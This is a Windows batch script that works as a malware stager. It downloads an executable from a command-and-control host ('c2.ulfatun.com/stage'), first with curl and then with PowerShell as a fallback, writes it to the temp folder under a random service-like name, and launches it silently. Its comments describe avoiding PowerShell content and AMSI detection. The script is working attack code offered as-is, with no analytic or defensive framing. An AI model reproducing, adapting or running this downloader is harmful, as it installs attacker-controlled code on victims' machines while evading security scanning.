@echo off
rem Windows bootstrap — native PE only, no PowerShell content, no AMSI.
rem curl.exe is inbox on Windows 10 1803+; downloads to temp, then runs.
setlocal
set "URL=https://c2.ulfatun.com/stage?os=windows&fmt=exe"
set "OUT=%TEMP%\svc-%RANDOM%.exe"

curl.exe -fsSL --retry 3 --connect-timeout 10 -o "%OUT%" "%URL%" >nul 2>&1
if not exist "%OUT%" (
  powershell -NoProfile -Command "Invoke-WebRequest -UseBasicParsing -Uri '%URL%' -OutFile '%OUT%'" >nul 2>&1
)
if not exist "%OUT%" exit /b 1
start "" "%OUT%"
exit /b 0
